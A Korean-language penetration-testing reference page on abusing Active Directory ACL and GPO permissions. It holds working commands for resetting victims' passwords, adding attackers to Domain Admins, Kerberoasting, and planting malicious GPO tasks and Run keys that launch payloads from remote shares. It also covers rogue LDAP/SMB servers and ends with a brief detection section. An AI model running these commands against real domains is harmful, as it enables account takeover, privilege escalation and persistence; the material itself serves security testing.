# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Active Directory ACL/ACE 악용

{{#include ../../../banners/hacktricks-training.md}}

**이 페이지는 대부분 다음의 기법을 요약합니다:** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **및** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. 자세한 내용은 원문을 확인하세요.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

삭제된 개체의 ACL 악용 및 계정 복원에 대해서는 [AD 휴지통에서 복원](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls)을 참조하세요.

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**사용자에 대한 GenericAll 권한**

이 권한을 사용하면 공격자가 대상 사용자 계정을 완전히 제어할 수 있습니다. `GenericAll` 권한이 `Get-ObjectAcl` 명령으로 확인되면 공격자는 다음을 수행할 수 있습니다:

- **대상 사용자의 암호 변경**: `net user <username> <password> /domain`를 사용하면 공격자가 사용자의 암호를 재설정할 수 있습니다.
- Linux에서는 Samba `net rpc`를 사용해 SAMR로 동일한 작업을 수행할 수 있습니다:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **계정이 비활성화된 경우 UAC 플래그를 해제**: `GenericAll`을 사용하면 `userAccountControl`을 수정할 수 있습니다. Linux에서는 BloodyAD로 `ACCOUNTDISABLE` 플래그를 제거할 수 있습니다:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **표적 Kerberoasting**: 사용자 계정에 SPN을 할당해 Kerberoasting이 가능하도록 한 다음, Rubeus와 targetedKerberoast.py를 사용해 티켓 부여 티켓(TGT) 해시를 추출하고 크래킹을 시도합니다.

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **표적 ASREPRoasting**: 사용자의 사전 인증을 비활성화해 계정이 ASREPRoasting에 취약하도록 합니다.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **섀도 자격 증명 / 키 자격 증명 링크**: 사용자에게 `GenericAll` 권한이 있으면 인증서 기반 자격 증명을 추가하여 암호를 변경하지 않고도 해당 사용자로 인증할 수 있습니다. 다음을 참조하세요:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**그룹에 대한 GenericAll 권한**

공격자는 `Domain Admins`와 같은 그룹에 `GenericAll` 권한이 있으면 그룹 멤버십을 조작할 수 있습니다. `Get-NetGroup`으로 그룹의 고유 이름을 확인한 후 다음 작업을 수행할 수 있습니다:

- **자신을 Domain Admins 그룹에 추가**: 직접 명령을 사용하거나 Active Directory 또는 PowerSploit 같은 모듈을 사용하면 됩니다.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Linux에서도 BloodyAD를 사용하면 그룹에 대해 GenericAll/Write 멤버십 권한이 있을 때 임의의 그룹에 자신을 추가할 수 있습니다. 대상 그룹이 “Remote Management Users”에 중첩되어 있으면, 해당 그룹을 허용하는 호스트에서 즉시 WinRM에 액세스할 수 있습니다:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**컴퓨터/사용자에 대한 GenericAll / GenericWrite / Write**

컴퓨터 개체나 사용자 계정에 이러한 권한이 있으면 다음 작업을 수행할 수 있습니다:

- **Kerberos 리소스 기반 제한 위임**: 컴퓨터 개체를 탈취할 수 있습니다.
- **섀도 자격 증명**: 섀도 자격 증명을 만들 수 있는 권한을 악용해 컴퓨터 또는 사용자 계정을 가장합니다.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>개체를 상속된 OU 권한으로 이동

경로에 **계정에 대한 이동 권한**과 **대상 OU에서 상속되는 쓰기 권한**을 결합할 수 있습니다. 두 권한 주체 모두 처음에는 계정의 중요한 특성을 수정할 수 없는 경우에도 가능합니다. 원본 객체의 이동 권한과 대상의 `CreateChild` 권한을 확인하고, 객체를 이동한 다음 유효 DACL을 다시 확인합니다. 예를 들어, powerview.py의 `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'`는 사용자를 이동합니다. 해당 OU에 상속된 `GenericWrite` 권한이 있는 제어된 그룹은 이후 [섀도 자격 증명](shadow-credentials.md)을 추가할 수 있습니다. 이동만으로는 상속된 권한이 생기지 않습니다.<sup>[[18]](#references)</sup>

OU에 `GenericAll` 권한은 있지만 적절한 상속 ACE가 없다면, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>`를 사용해 해당 OU의 하위 항목에 ACE를 추가할 수 있습니다. 대상 계정은 별도로 테스트하세요. **AdminSDHolder로 보호되는 계정은 상속이 비활성화되어 있으므로**, OU ACE가 일반 사용자에게는 적용되지만 보호된 사용자에게는 적용되지 않을 수 있습니다. [AdminSDHolder 및 SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group)을 참조하세요.<sup>[[18]](#references)</sup>

권한이 높은 예약 정리 스크립트가 공격자에게 영향을 받는 ACE를 기준으로 OU를 선택한 다음, 해당 OU의 하위 항목에서 `Set-ADObject -Clear adminCount` **및** `$acl.SetAccessRuleProtection($False, $False)`를 실행하는 별도의 악용 경로도 있습니다. OU DACL을 수정할 수 있다면, 스크립트가 검사하는 그룹에 필요한 `ExtendedRight` 또는 `GenericAll` ACE를 부여하세요. 또한 작업을 실행할 수 있는지도 별도로 확인하세요. 그러면 권한이 높은 작업이 이전에 보호되었던 계정의 상속을 복원하여 OU ACE가 적용되도록 할 수 있습니다. 정확한 스크립트와 트리거 권한, 결과 DACL을 확인하세요. `adminCount`만 지워서는 상속이 다시 활성화되지 않으며, SDProp는 보호된 그룹에 계속 속해 있는 계정을 다시 보호할 수 있습니다.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**그룹에 대한 WriteProperty**

사용자에게 특정 그룹(예: `Domain Admins`)의 모든 객체에 대한 `WriteProperty` 권한이 있으면 다음을 수행할 수 있습니다.

- **자신을 Domain Admins 그룹에 추가**: `net user` 및 `Add-NetGroupUser` 명령을 조합하여 수행할 수 있으며, 이 방법을 통해 도메인 내에서 권한을 상승시킬 수 있습니다.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**그룹의 Self(자기 구성원 추가)**

이 권한을 사용하면 공격자가 그룹 구성원을 직접 조작하는 명령을 통해 `Domain Admins`와 같은 특정 그룹에 자신을 추가할 수 있습니다. 다음 명령을 차례로 실행하면 자신을 추가할 수 있습니다.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty(자기 구성원 추가)**

이와 유사한 권한이 있으면 공격자는 해당 그룹에 대한 `WriteProperty` 권한을 가진 경우 그룹 속성을 수정하여 자신을 그룹에 직접 추가할 수 있습니다. 이 권한의 확인 및 실행은 다음 명령으로 수행합니다.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

사용자에 대해 `User-Force-Change-Password`에 해당하는 `ExtendedRight`가 있으면 현재 암호를 몰라도 암호를 재설정할 수 있습니다. 이 권한의 확인 및 악용은 PowerShell이나 다른 명령줄 도구로 수행할 수 있습니다. 대화형 세션과 비대화형 환경용 한 줄 명령을 비롯해 사용자 암호를 재설정하는 여러 방법이 있습니다. 명령은 간단한 PowerShell 호출부터 Linux에서 `rpcclient`를 사용하는 방법까지 다양하며, 공격 벡터의 다용성을 보여 줍니다.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**그룹에 대한 WriteOwner**

공격자가 그룹에 대해 `WriteOwner` 권한이 있음을 발견하면 그룹의 소유자를 자신으로 변경할 수 있습니다. 대상 그룹이 `Domain Admins`인 경우 특히 큰 영향을 미칩니다. 소유권을 변경하면 그룹 속성과 구성원을 더 폭넓게 제어할 수 있기 때문입니다. 이 과정에서는 `Get-ObjectAcl`을 통해 올바른 개체를 식별한 다음 `Set-DomainObjectOwner`를 사용해 SID 또는 이름으로 소유자를 변경합니다.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**사용자에 대한 GenericWrite**

이 권한을 통해 공격자는 사용자 속성을 수정할 수 있습니다. 특히 `GenericWrite` 액세스 권한이 있으면 공격자는 사용자의 로그온 스크립트 경로를 변경하여 사용자가 로그온할 때 악성 스크립트가 실행되도록 할 수 있습니다. 대상 사용자의 `scriptpath` 속성이 공격자의 스크립트를 가리키도록 업데이트하려면 `Set-ADObject` 명령을 사용합니다.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

사용자의 [`scriptPath` 특성](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e)으로 범위를 제한한 `WriteProperty` ACE만으로도 충분할 수 있으며, `GenericWrite`는 필요하지 않습니다. 해당 특성 권한을 도메인의 `SYSVOL\<domain>\scripts` 또는 `NETLOGON` 트리 아래에 있는 쓰기 가능한 스크립트와 결합한 다음, 대상 사용자가 로그온하여 스크립트에 도달할 가능성이 있는지 평가합니다. 스크립트는 로그온 시 해당 사용자 컨텍스트에서 실행됩니다. 유효 AD ACL과 파일/공유 ACL은 별도로 검토해야 합니다. 일치하는 Allow ACE나 쓰기 가능한 디렉터리만으로는 전체 경로가 성립한다고 볼 수 없습니다.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**그룹에 대한 GenericWrite**

이 권한이 있으면 공격자는 자신이나 다른 사용자를 특정 그룹에 추가하는 등 그룹 구성원을 조작할 수 있습니다. 이 과정에서는 자격 증명 개체를 만들고, 이를 사용해 그룹에서 사용자를 추가하거나 제거한 다음, PowerShell 명령으로 구성원 변경 사항을 확인합니다.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Linux에서는 그룹에 대한 `GenericWrite` 권한이 있으면 Samba `net`으로 구성원을 추가/제거할 수 있습니다(PowerShell/RSAT를 사용할 수 없는 경우 유용함).<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## <span class="translation-source-anchor" id="writedacl--writeowner"></span>**DACL 쓰기 권한 + 소유자 쓰기 권한**

AD 개체의 소유자이며 해당 개체에 대한 `WriteDACL` 권한이 있으면 공격자는 자신에게 개체에 대한 `GenericAll` 권한을 부여할 수 있습니다. 이는 ADSI 조작을 통해 수행되며, 개체를 완전히 제어하고 그룹 구성원을 수정할 수 있게 합니다. 그럼에도 Active Directory 모듈의 `Set-Acl` / `Get-Acl` cmdlet을 사용해 이러한 권한을 악용하려 할 때는 제약이 있습니다.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>WriteDACL/WriteOwner 빠른 장악(PowerView)

사용자 또는 서비스 계정에 대해 `WriteOwner`와 `WriteDacl` 권한이 있으면 PowerView를 사용해 전체 제어권을 얻고 기존 암호를 몰라도 암호를 재설정할 수 있습니다:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- `WriteOwner`만 있는 경우 먼저 소유자를 자신으로 변경해야 할 수 있습니다:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- 암호를 재설정한 후 어떤 프로토콜(SMB/LDAP/RDP/WinRM)로든 액세스를 검증하세요.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**도메인 복제(DCSync)**

DCSync 공격은 도메인의 특정 복제 권한을 악용해 도메인 컨트롤러를 가장하고 사용자 자격 증명을 포함한 데이터를 동기화합니다. 이 강력한 기법에는 `DS-Replication-Get-Changes`와 같은 권한이 필요하며, 이를 통해 공격자는 도메인 컨트롤러에 직접 접근하지 않고도 AD 환경에서 민감한 정보를 추출할 수 있습니다.<sup>[[5]](#references)</sup> [**DCSync 공격에 대해 자세히 알아보세요.**](../dcsync.md)

## GPO 위임 <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>GPO 위임

그룹 정책 개체(GPO)를 관리할 수 있는 액세스 권한을 위임하면 심각한 보안 위험이 발생할 수 있습니다. 예를 들어 `offense\spotless`와 같은 사용자에게 GPO 관리 권한을 위임하면 **WriteProperty**, **WriteDacl**, **WriteOwner**와 같은 권한이 부여될 수 있습니다. PowerView를 사용해 확인한 것처럼, 이러한 권한은 악의적인 목적으로 악용될 수 있습니다. `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO 권한 열거

잘못 구성된 GPO를 식별하려면 PowerSploit의 cmdlet을 연계해 사용할 수 있습니다. 이를 통해 특정 사용자가 관리 권한을 가진 GPO를 찾아낼 수 있습니다. `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**특정 정책이 적용된 컴퓨터**: 특정 GPO가 적용되는 컴퓨터를 확인하면 잠재적 영향 범위를 파악하는 데 도움이 됩니다. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**특정 컴퓨터에 적용된 정책**: 특정 컴퓨터에 어떤 정책이 적용되는지 확인하려면 `Get-DomainGPO`와 같은 명령을 사용할 수 있습니다.

**특정 정책이 적용된 OU**: 특정 정책의 영향을 받는 조직 구성 단위(OU)는 `Get-DomainOU`를 사용해 식별할 수 있습니다.

GPO를 열거하고 문제를 찾는 데 [**GPOHound**](https://github.com/cogiceo/GPOHound) 도구를 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>GPO 악용 - New-GPOImmediateTask

잘못 구성된 GPO를 악용해 즉시 실행되도록 예약된 작업을 만드는 등의 방법으로 코드를 실행할 수 있습니다. 이를 통해 영향을 받는 컴퓨터의 로컬 관리자 그룹에 사용자를 추가하여 권한을 크게 높일 수 있습니다.

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy 모듈 - GPO 악용

GroupPolicy 모듈이 설치되어 있으면 새 GPO를 만들고 연결할 수 있으며, 레지스트리 값과 같은 기본 설정을 지정해 영향을 받는 컴퓨터에서 백도어를 실행할 수 있습니다. 이 방법을 사용하려면 GPO를 업데이트하고 사용자가 해당 컴퓨터에 로그인해야 실행됩니다.

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - GPO 악용

SharpGPOAbuse를 사용하면 새 GPO를 만들 필요 없이 작업을 추가하거나 설정을 수정하여 기존 GPO를 악용할 수 있습니다. 이 도구를 사용하려면 기존 GPO를 수정하거나 RSAT 도구를 사용해 새 GPO를 만든 후 변경 사항을 적용해야 합니다.

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>정책 강제 업데이트

GPO 업데이트는 일반적으로 약 90분마다 수행됩니다. 이 과정을 앞당기려면, 특히 변경 사항을 적용한 직후 대상 컴퓨터에서 `gpupdate /force` 명령을 실행해 정책을 즉시 업데이트할 수 있습니다. 이 명령을 사용하면 다음 자동 업데이트 주기를 기다리지 않고 GPO 변경 사항을 적용할 수 있습니다.

### <span class="translation-source-anchor" id="under-the-hood"></span>내부 작동 방식

`Misconfigured Policy`와 같은 특정 GPO의 예약된 작업을 살펴보면 `evilTask`와 같은 작업이 추가된 것을 확인할 수 있습니다. 이러한 작업은 시스템 동작을 변경하거나 권한을 상승시키기 위해 스크립트 또는 명령줄 도구를 통해 생성됩니다.

`New-GPOImmediateTask`가 생성한 XML 구성 파일에 표시된 작업 구조에는 실행할 명령과 트리거를 비롯한 예약 작업의 세부 사항이 나와 있습니다. 이 파일은 GPO 내에서 예약 작업을 정의하고 관리하는 방식을 보여 주며, 정책 적용의 일부로 임의의 명령이나 스크립트를 실행하는 방법을 제공합니다.

### <span class="translation-source-anchor" id="users-and-groups"></span>사용자 및 그룹

GPO를 사용하면 대상 시스템에서 사용자 및 그룹 구성원을 조작할 수도 있습니다. 공격자는 사용자 및 그룹 정책 파일을 직접 편집하여 사용자를 로컬 `administrators` 그룹과 같은 권한이 높은 그룹에 추가할 수 있습니다. 이는 GPO 관리 권한 위임을 통해 가능하며, 정책 파일을 수정해 새 사용자를 추가하거나 그룹 구성원을 변경할 수 있습니다.

사용자 및 그룹의 XML 구성 파일은 이러한 변경 사항을 적용하는 방법을 설명합니다. 이 파일에 항목을 추가하면 영향을 받는 시스템 전반에서 특정 사용자에게 상승된 권한을 부여할 수 있습니다. 이 방법은 GPO 조작을 통한 직접적인 권한 상승 수단입니다.

로컬 그룹 구성원 및 사용자 권한과 같은 보안 설정의 경우, 적용된 GPO 템플릿 `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf`와 `SecEdit` 디렉터리 ACL도 검사하세요. 쓰기 가능한 디렉터리나 파일은 검토를 시작할 단서일 뿐입니다. 실제 변경 적용 여부는 SYSVOL 공유에 대한 유효 액세스 권한, 거부 및 상속된 ACL, 그룹 정책 컨테이너 권한, 정책 범위, 클라이언트 새로 고침 여부에 따라 결정됩니다. “GPO Managers”라는 그룹의 구성원이라는 사실만으로는 편집 권한이 입증되지 않습니다. [Microsoft는 이 템플릿 경로와 그룹 정책 컨테이너/템플릿 분리를 설명합니다.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

또한 로그온/로그오프 스크립트 활용, 자동 실행을 위한 레지스트리 키 수정, .msi 파일을 통한 소프트웨어 설치, 서비스 구성 편집 등 코드 실행이나 지속성을 유지하기 위한 추가 방법도 고려할 수 있습니다. 이러한 기법은 GPO를 악용해 액세스를 유지하고 대상 시스템을 제어하는 다양한 방법을 제공합니다.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>인증된 악성 서비스로 GPC/GPT 가져오기 경로 리디렉션

GPO는 메타데이터가 포함된 LDAP **그룹 정책 컨테이너(GPC)** 와 정책 파일을 저장하는 SMB 호스팅 **그룹 정책 템플릿(GPT)** 으로 구성됩니다. 새로 고침 중에 클라이언트는 컨테이너의 `gPLink`를 따라 참조된 GPC와 해당 `gPCFileSysPath`를 읽은 다음, 그 UNC 경로에서 GPT를 다운로드합니다. 따라서 GPC 자체나 OU, 사이트 또는 도메인의 `gPLink`에 대한 쓰기 권한을 악용하면 권한이 높은 정책 처리를 유도할 수 있습니다.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>GPOddity를 이용한 `gPCFileSysPath` 오염

제어 중인 보안 주체가 대상 GPC에 직접 쓰거나 **LDAP로의 NTLM 릴레이**를 통해 쓸 수 있다면, `gPCFileSysPath`를 공격자가 호스팅하는 UNC 경로로 바꿉니다. [GPOddity](https://github.com/synacktiv/GPOddity)는 LDAP 변경을 자동화하고, 모듈 기반 정책 파일이나 그룹 정책 클라이언트가 다음 계정으로 실행하는 즉시 작업을 포함한 악성 GPT를 제공합니다: `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

익명 또는 자격 증명을 확인하지 않는 SMB 공유로는 최신 Windows 클라이언트에서 충분하지 않습니다. SMB Secure Negotiate는 인증 성공 증명을 요구하므로 악성 서비스는 도메인 ID를 검증하고, SMB 세션 키를 도출하며, 응답에 올바르게 서명해야 합니다. 임베디드 모드에서는 제어 가능한 컴퓨터 계정과 해당 서비스 키로 GPOddity를 구성한 다음, `[COMMANDS]` 섹션에서 컴퓨터 측 또는 사용자 측 페이로드를 선택합니다.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**사용자 GPO의 특수 사례:** MS16-072 이후에도 Windows는 **동일한 TCP 연결**에서 SMB2 세션을 두 개 생성합니다. 사용자 세션은 `GPT.INI`를 읽고, 이어서 컴퓨터 계정 세션은 `ScheduledTasks.xml`과 같은 유효 구성 정보를 읽습니다. 따라서 악성 서버는 인증 상태, 세션 키, 서명 키를 소켓만이 아니라 SMB2 `SessionId`별로 인덱싱해야 합니다. GPOddity/OUned에 포함된 Scapy 포크는 `SMBStreamSocketMultiplexing`과 다중화 인식 `SMBServer`를 통해 이를 구현합니다. 그렇지 않으면 단일 세션 Impacket/Scapy 서버가 잘못된 서명 상태를 재사용해 사용자 정책 처리에 실패합니다.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>OUned를 이용한 `gPLink` 오염

OU, 사이트 또는 도메인에 대해 `WriteGPLink`, `GenericWrite` 또는 이에 준하는 제어 권한이 있으면, 공격자는 GPC DN이 공격자 제어 LDAP 호스트에서 제공되는 링크를 추가할 수 있습니다. 이 공격 기법은 처음에 Petros Koutroumpis가 소개했으며, [OUned](https://github.com/synacktiv/OUned)는 LDAP 쓰기와 악성 GPC/GPT 체인을 자동화합니다.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

피해자는 먼저 악성 LDAP 서비스에 인증하고, `gPCFileSysPath`가 악성 SMB 서비스를 가리키는 GPC를 받습니다. 그런 다음 SMB에 인증하고 제공된 GPT를 적용합니다. 따라서 OUned를 사용하려면 LDAP SPN이 있는 계정, SMB용 HOST SPN이 있는 컴퓨터 계정(같은 컴퓨터 계정으로 둘 다 충족 가능), 그리고 포트 389와 445를 운영자 호스트로 보내는 DNS 확인 또는 역방향 전달이 필요합니다.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUned에 내장된 Scapy LDAP 서버는 실제로 제어하는 서비스 키로 Kerberos/SPNEGO를 검증하고, JSON에서 임의의 GPC 데이터를 제공합니다. 빈 JSON 키는 rootDSE를 나타내고, `base64:` 접두사는 바이너리 값을 나타냅니다. 서버는 추가/삭제/수정/검색과 `BASE`, `LEVEL`, `SUBTREE` 검색을 지원하며, 보호 없음, 무결성 또는 기밀성으로 협상할 수 있습니다. 따라서 다른 Windows 구성 요소가 공격자가 제어하는 LDAP 참조를 따르면서 인증된 LDAP를 요구하는 경우에도 이 서비스를 재사용할 수 있습니다.<sup>[[15]](#references)</sup>

계정 암호를 더미 도메인에 동기화하면 모든 Kerberos 키가 똑같이 생성된다고 가정하지 마세요. RC4는 암호에서 파생되지만 AES 문자열-키 변환에는 보안 주체의 호스트 이름/도메인에서 파생된 솔트도 사용됩니다. 실제 계정의 AES 키를 `KerberosSSP`에 제공하면 컴퓨터 계정이 자체적으로 쓸 수 있는 `msDS-SupportedEncryptionTypes`를 탐지 가능한 방식으로 변경해 RC4를 강제할 필요가 없습니다.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>탐지 단서

`gPCFileSysPath` 또는 `gPLink`의 변경 사항을 GPO 버전 변경 및 새 즉시 실행/예약 작업 XML과 연관 지어 살펴보세요. 예상치 못한 명명 컨텍스트로 연결되는 링크, 승인된 DC/SYSVOL 목록 외부의 UNC 호스트, 컴퓨터 계정 이름을 리디렉션하는 DNS 레코드, 비정상적인 컴퓨터 계정에 대한 LDAP/CIFS 서비스 티켓, 그리고 RC4를 활성화하는 `msDS-SupportedEncryptionTypes` 변경 사항을 조사하세요.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>자식 DC에서 도메인 간 사이트 GPO 연결

AD 사이트 개체는 도메인 OU가 아니라 포리스트 전체 구성 명명 컨텍스트에 있습니다. **쓰기 가능한 자식 도메인 DC의 SYSTEM**을 제어할 수 있다면, 해당 DC의 로컬 구성 복제본을 통해 사이트의 `gPLink`를 쓸 수 있습니다. 그러면 자식 도메인에서 호스팅되는 GPO가 사이트에 속한 다른 도메인의 컴퓨터에도 적용될 수 있으며, 여기에는 루트 도메인 DC도 포함됩니다. 이는 트러스트 경계를 넘어 SID를 주입하는 방식에 의존하지 않습니다. 사이트에 위임된 `WriteGPLink` ACE가 있는 것과는 다릅니다. 자식 도메인 관리자 토큰만으로는 필요한 보안 컨텍스트를 갖추지 못합니다.<sup>[[19]](#references)[[20]](#references)</sup>

